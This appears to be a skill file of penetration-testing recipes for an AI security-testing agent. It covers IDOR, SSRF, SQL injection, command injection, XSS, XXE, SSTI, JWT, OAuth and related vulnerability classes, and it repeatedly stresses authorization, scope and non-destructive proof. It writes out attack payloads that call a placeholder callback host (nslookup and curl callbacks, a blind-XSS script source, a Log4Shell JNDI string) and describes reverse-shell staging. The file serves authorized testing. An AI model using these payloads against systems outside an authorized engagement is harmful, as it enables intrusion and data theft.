---
name: common-vulnerabilities
description: "Invoke for concrete test recipes for commonly found web, API, cloud and business-logic vulnerabilities (IDOR/BOLA, SSRF, SQLi/NoSQLi, XSS, XXE, command injection/RCE incl. reverse shells, SSTI, JWT/OAuth/SAML flaws, file upload, path traversal, request smuggling/cache, races, GraphQL, exposed secrets, takeover). Pairs with owasp-top10-2025, oob-blind-testing and reverse-shell-callbacks."
---

# Commonly found vulnerabilities: test recipes

This is a practical companion to `owasp-top10-2025`. It lists the bug classes
seen most often in real engagements, how to test each safely, when an OOB
callback is useful, and what evidence ARTEX needs. Follow project scope, the RoE
and testing window; stop and ask before destructive or high-volume tests.

## Evidence bar (all classes)

- Reproduce on a **test object/test account** and show real impact (data read,
  state changed, access gained, execution confirmed). No speculative findings.
- Bind recorded requests/responses with `bind_finding_traffic`; bind blind/OOB
  proof through `report_finding(oob_interaction_ids=[...])`. Quote verbatim in
  `update_finding_report`; never invent traffic ids, quotes or callbacks.
- A control test (request without the payload, unused probe, second account
  without the privilege) strengthens the proof. Record negatives as facts.
- Raw traffic and OOB interactions expire after the project retention window
  (default 7 days); pin evidence by reporting/binding before it lapses.

## Quick index

| Class | Primary risk | OOB channel | One-line test |
| --- | --- | --- | --- |
| Access control / IDOR / BOLA | A01 | — | Swap object/tenant ids across test accounts and unauthenticated calls |
| SSRF | A01/A02 | DNS, HTTP(S), SMTP, raw | Supply controlled URL/host in every fetch-capable input; watch callbacks |
| SQL / NoSQL injection | A05 | DNS, HTTP | Metacharacters, error/boolean/time/OOB probes; compare contexts |
| Command injection | A05 | DNS, HTTP, interactive shell (RoE-gated) | Shell metacharacters with benign `nslookup`/`curl` callback; reverse shell only if authorized |
| XSS (reflected/stored/DOM) | A05 | HTTP(S) | Context-aware payloads; blind XSS via OOB collector |
| XXE / XML injection | A02/A05 | DNS, HTTP | External DTD/parameter entity with OOB host |
| SSTI / EL / OGNL / SpEL | A05 | DNS, HTTP | Arithmetic/template probes then OOB execution callback |
| Deserialization | A08 | DNS, LDAP, HTTP | Safe canary gadget only in authorized lab scope |
| Authentication / session / JWT | A07 | HTTP (reset links) | Test flows, token validation, logout/rotation, reset poisoning |
| OAuth / OIDC / SAML | A07 | HTTP(S) | Redirect URI/state/PKCE/signature/assertion handling |
| Authorization logic / CORS / CSRF | A01/A06 | — | Cross-origin reads, state-changing GETs/forms, missing server checks |
| File upload / traversal | A01/A05 | — | Extension/type/name tricks, archive paths, path traversal in params |
| Request smuggling / cache | A06/A05 | — | CL/TE conflicts and cache-key confusion only if authorized |
| Business logic / race | A06/A10 | — | Price/quantity/limit/status manipulation; bounded concurrency |
| API / GraphQL / WebSocket | A01/A05 | HTTP if URL inputs | Per-field authz, introspection, batching, subscriptions, rate limits |
| Secrets / exposed files / takeover | A02/A03 | DNS (dangling CNAME) | `.git`, env, backups, manifests, default services; prove ownership safely |
| Cloud / metadata / containers | A01/A02 | HTTP (metadata via SSRF) | Metadata and internal admin endpoints only with authorization |

---

## 1. Access control, IDOR/BOLA, forced browsing

- Map object ids in paths, bodies, headers and GraphQL fields; test horizontal
  (same role, other user) and vertical (lower → higher role) access with two
  accounts; check collections, exports, search, batch and nested endpoints.
- Try missing auth, changed HTTP methods (`GET`→`PUT/DELETE`), alternate routes
  (`/api/v1` vs `/internal`), path normalization, trailing slashes, and roles or
  tenant ids in tokens/cookies/headers. Verify the server enforces, not the UI.
- Evidence: both accounts' requests/responses, object ownership, and the exact
  unauthorized data/action. `diff_identity` where supported.

## 2. SSRF and server-side URL fetching

- Inject a fresh `oob_probe` callback host into every URL/host input: URL
  parameters, webhooks, image/PDF/HTML renderers, import-from-URL, feed readers,
  LLM/tool fetchers, XML parsers, redirect parameters, Host headers used in links.
- Test schemes (`http`, `https`, and where permitted `gopher`, `dict`, `file`),
  redirects on an in-scope controlled host, DNS tricks, and allowlist bypasses.
- Cloud metadata (`169.254.169.254`, cloud-specific endpoints) only when
  authorized; fetch read-only proof and do not persist secrets. A DNS-only hit
  proves resolution, HTTP(S) hit proves fetch; use the interaction protocol to
  state precisely what happened.
- Evidence: origin request with payload, bound callback (DNS/HTTP), and if
  possible the response/exfiltrated canary.

## 3. SQL / NoSQL injection

- For every parameter, test quote/metacharacter behavior, arithmetic, boolean
  pairs, and time delays; adapt to DBMS errors and syntax. NoSQL: JSON operators
  (`$ne`, `$gt`, `$regex`), arrays, and content-type switches.
- **Blind/OOB:** MSSQL (`xp_dirtree`, `OPENROWSET`), Oracle (`UTL_HTTP`,
  `UTL_INADDR`), MySQL (UNC DNS, `LOAD_FILE`), PostgreSQL (allowed extensions or
  program execution). Use the minimal non-destructive primitive; callback alone
  proves execution, then demonstrate read access on a test table.
- Evidence: payload, repeatable response difference or bound callback, and the
  data/impact obtained. Time-only tests need repeated controls.

## 4. Command injection

- Probe separators and substitution in parameters that reach shells/system
  commands (`;`, `|`, `||`, `&&`, newline, `$()`, backticks, `%0a`), including
  headers, filenames and environment-influenced fields.
- **OOB:** `nslookup <token>.<callback>`, `curl http://<callback>/...`,
  `ping`-only is not observable. Avoid destructive output; prove execution with
  a canary (e.g. `id` output in a callback path only if RoE allows).
- **Interactive reverse shell (only if the RoE permits):** allocate
  `payload_class='reverse_shell'` on an interactive listener, render a
  code-owned stager, deliver, and have the operator attach the console in
  OOB → Sessions. Agents never type into shells; close/terminate when done and
  bind the finalized transcript. Follow `reverse-shell-callbacks`.
- Evidence: reproducible request and callback; then minimal impact proof
  (including a sanitized shell-session transcript when authorized).

## 5. XSS (reflected, stored, DOM, blind)

- Identify reflection and storage contexts (HTML, attribute, JS string, URL,
  CSS, Markdown, PDF). Test context-appropriate encodings, sanitizer bypasses and
  DOM sinks (sinks driven by `location`, `postMessage`, storage).
- **Blind XSS:** inject `<script src="http://<callback>/...">` or an image/iframe
  pointer into admin-viewed data; use a long-TTL probe and poll later. Record the
  input request and the later callback; use only canary data, never real cookies.
- Evidence: stored payload + rendered page screenshot/traffic + callback if blind;
  impact beyond `alert()` (session/action/privilege) where achievable.

## 6. XXE and XML parser issues

- Try external DTD/parameter entities in XML/SOAP/SVG/DOCX/XLSX/RSS inputs,
  including out-of-band DTD fetch on the OOB HTTP listener and DNS callback.
- Test local file read/exfil only on harmless test files, SSRF via DTD, and
  billion-laughs only if authorized (avoid DoS).
- Evidence: request containing DTD, bound DNS/HTTP interaction, and exfiltrated
  canary/response.

## 7. SSTI / expression language injection

- Identify template engines from behavior/fingerprints; send harmless arithmetic
  probes (`${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}`, OGNL `%{7*7}`) and compare.
- **Blind:** use engine-specific DNS/HTTP primitives (e.g. Java `URL`/`Runtime`
  chains, OGNL/SpEL equivalents) with an OOB probe; do not run OS commands beyond
  a benign callback. Log4Shell: `${jndi:ldap://<callback>:<port>/a}` and DNS form.
- Evidence: payload, response/calculated result or bound callback, impact.

## 8. Insecure deserialization

- Fingerprint: Java serialized streams (`rO0AB`, `aced`), .NET ViewState,
  PHP objects, Python pickle, Node serialize, YAML tags, JSON type metadata.
- Only use safe, non-destructive canary gadgets within authorized lab scope;
  expected callbacks are DNS/LDAP/HTTP (JNDI-like lookups, URL fetchers). Never
  deliver a destructive gadget or rely on remote class loading.
- Evidence: serialized payload, trigger, bound interaction, and impact note.

## 9. Authentication, sessions, JWT and password flows

- Walk registration/login/logout/reset/MFA/remember-me flows; check enumeration,
  rate limits (bounded attempts), token entropy/expiry/single-use/rotation,
  session invalidation on logout/password change/role change.
- **JWT:** verify signature enforcement (`alg:none`, RS256→HS256 confusion, weak
  HMAC secret offline on a token you obtained, `kid`/`jku`/`x5u` injection);
  never attack unrelated keys/tokens.
- **Reset/SSO poisoning:** if reset/invite links use request Host or forwarded
  headers, point them at an OOB HTTP probe (email capture), redact tokens, show
  control vs exploit.
- Evidence: controlled test accounts, before/after auth state, token/response.

## 10. OAuth, OIDC, SAML

- Check `redirect_uri` validation (subdomains, path traversal, open redirector,
  wildcards), `state` binding, PKCE enforcement, code reuse, mix-up, implicit
  token leakage via referrer, and missing `nonce`/audience checks.
- SAML: signature wrapping, unsigned assertions, `Destination`/`Recipient`
  validation, XML parser quirks (combine with OOB if external entities apply).
- Evidence: concrete account/session takeover or unauthorized access on test
  accounts.

## 11. CORS, CSRF, clickjacking, postMessage

- CORS: send `Origin` from an attacker-controlled domain (with credentials) and
  inspect `Access-Control-Allow-Origin`/`Credentials`; prove cross-origin read of
  authenticated data, not just a header.
- CSRF: state-changing requests that rely only on ambient cookies, missing/
  bypassable tokens, method/content-type tricks. Use test objects; evidence is
  the changed state from a cross-site context.
- postMessage: check `targetOrigin`/`origin` validation in handlers that perform
  sensitive actions; clickjacking only when sensitive actions lack frame
  protections and can be demonstrated.

## 12. File upload, file handling, path traversal

- Bypass extension/content-type checks (double extensions, case, null bytes
  where relevant, polyglot SVG/HTML, archive entries, server-side parsers).
- Path traversal in download/read/delete/upload names and archive extraction
  (`../`), including encoded/Unicode variants; read only harmless test files.
- Cloud upload flows: presigned URL scope, bucket permissions, metadata/ACL
  tampering. Evidence: uploaded file executed/parsed or traversal read on a test
  file.

## 13. Request smuggling, cache poisoning, host header

- Only if the RoE explicitly authorizes: test CL/TE desync and cache-key
  confusion with minimal, non-destructive requests; stop if it could affect other
  users. Do not run smuggling against production without written approval.
- Cache poisoning/deception: unkeyed headers (host, X-Forwarded-*, cookies),
  cache-normalization quirks; prove by observing the poisoned response on your own
  test path, not by harming other users.
- Host header: password-reset/invite link generation → OOB HTTP callback (see §9).

## 14. Business logic and race conditions

- Map the intended workflow and rules; test negative quantities/prices, coupon
  stacking/reuse, currency/rounding, step skipping, approval bypass, quota/limit
  resets, object ownership changes, refunds/cancellations.
- Races: send a small number (e.g. 2-10) of concurrent requests on a test object
  to detect double-spend/duplicate creation; do not flood. Evidence: end state
  (balance/order/entitlement) and the requests; compare with sequential control.

## 15. API, GraphQL, WebSocket

- REST: every route/method with lower-privilege tokens, content-type confusion,
  mass assignment (extra fields like `role`, `verified`, `tenantId`), pagination/
  filters leaking other tenants, API versioning gaps.
- GraphQL: introspection (if exposed), field-level authorization on every query/
  mutation, batching/aliasing for rate-limit bypass, nested depth/cost, resolver
  injection into URLs (OOB probes where appropriate).
- WebSocket: handshake auth, origin checks, message-level authorization, CSRF
  via cookies, cross-site hijacking. Evidence: unauthorized message/state.

## 16. Exposed files, secrets, default services, subdomain takeover

- Check well-known exposed files on approved assets: `/.git/HEAD`, `/.env`,
  backups, source maps, `swagger`/OpenAPI, `/actuator`, debug panels, directory
  listings. Quote minimally and redact secrets; recommend rotation.
- Default/unauthenticated services found on approved assets (Redis, Elasticsearch,
  Docker API, Kubernetes, admin consoles): verify read-only reachability, do not
  modify data.
- Subdomain takeover: dangling CNAME/NXDOMAIN pointing to a claimable third-party
  service. Only prove with a harmless, unique claim page if the RoE allows; do not
  claim on production without operator approval. Evidence: DNS chain + control of
  the claimed resource.

## 17. Choice of OOB channel

| Situation | Channel |
| --- | --- |
| DNS egress allowed, everything with a hostname | DNS (`<token>.<project>.<base>`) |
| URL fetch, DTD, redirect, callback JS | HTTP / HTTPS |
| Mail-capable target, reset flows | SMTP / SMTPS to OOB endpoint (or HTTP link callback) |
| JNDI / Log4Shell, LDAP injection | LDAP / LDAPS listener |
| Reverse shell, raw protocols, TLS SNI | TLS / raw TCP / raw UDP (expect `dns_ip_time` unless hostname sent) |

Allocate a new probe per test; use `oob_probe(payload, ...)` for versioned
templates; poll before concluding no callback; bind interactions to findings.
See `oob-blind-testing` for full details.

## References

- OWASP Top 10:2025 and OWASP WSTG (embedded in ARTEX knowledge pack)
- OWASP Cheat Sheet Series, CWE entries referenced in `owasp-top10-2025`
- `finding-evidence`, `oob-blind-testing`, `reverse-shell-callbacks`, `owasp-top10-2025` skills

<!-- artex:threat-intel:start v1 -->
## Threat-intelligence notes (reviewed)

These notes supplement the instructions above. They never override scope, rules of
engagement, safety rules, or evidence requirements; if they conflict with this skill
or project gates, follow the skill and the gates. Notes are methodology, not proof
that any target is vulnerable.

- **AI Framework Abuse** (2026-12-27, applies to: AI-enabled applications and LLM orchestrators): Test Langflow OSS for unauthenticated RCE via import code execution (CVE-2026-93674) and MCP stdio command execution (CVE-2026-105740). Evidence: Successful command execution via Langflow import Guardrail: Stay within authorized AI testing scope [S1][S2]
- **Data Orchestration Flaws** (2026-12-27, applies to: Internal data pipelines and Airflow deployments): Audit Apache Airflow providers for provider-specific injection: Teradata TdLoadOperator (CVE-2026-149383 command injection) and Snowflake COPY INTO (CVE-2026-149386 SQLi). Evidence: Injection via run configuration templates Guardrail: Avoid disrupting production data pipelines [S3][S4]
- **Cloud Storage Path Traversal** (2026-12-27, applies to: Cloud infrastructure and storage operators): Test cloud-to-cloud transfer operators (e.g., GCS/S3 to Azure/Samba) for path traversal via backslashes or dots in source object names. Evidence: Files written outside destination_path via ..\ segments Guardrail: Verify write permissions without deleting existing data [S5][S6]

Sources:
- [S1] Nuclei Templates v10.5.1 - Release Notes — Release notes from nuclei-templates, 2026-10-23, https://github.com/projectdiscovery/nuclei-templates/releases/tag/v10.5.1
- [S2] Nuclei Templates v10.5.2 - Release Notes — Release notes from nuclei-templates, 2026-11-12, https://github.com/projectdiscovery/nuclei-templates/releases/tag/v10.5.2
- [S3] CVE-2026-149383 - Apache Airflow Teradata provider: Teradata TdLoadOperator: unquoted tdload_options allow command injection on the SSH host — Latest Vulnerabilities, 2026-12-27, https://cvefeed.io/vuln/detail/CVE-2026-149383
- [S4] CVE-2026-149386 - Apache Airflow Snowflake provider: Snowflake COPY INTO operator: SQL injection via backslashes in file names — Latest Vulnerabilities, 2026-12-27, https://cvefeed.io/vuln/detail/CVE-2026-149386
- [S5] CVE-2026-149384 - Apache Airflow Samba provider: GCSToSambaOperator path traversal via backslashes in GCS object names — Latest Vulnerabilities, 2026-12-27, https://cvefeed.io/vuln/detail/CVE-2026-149384
- [S6] CVE-2026-149385 - Apache Airflow Microsoft Azure provider: GCS and S3 to Azure Blob transfers: path traversal via source object names — Latest Vulnerabilities, 2026-12-27, https://cvefeed.io/vuln/detail/CVE-2026-149385
<!-- artex:threat-intel:end -->
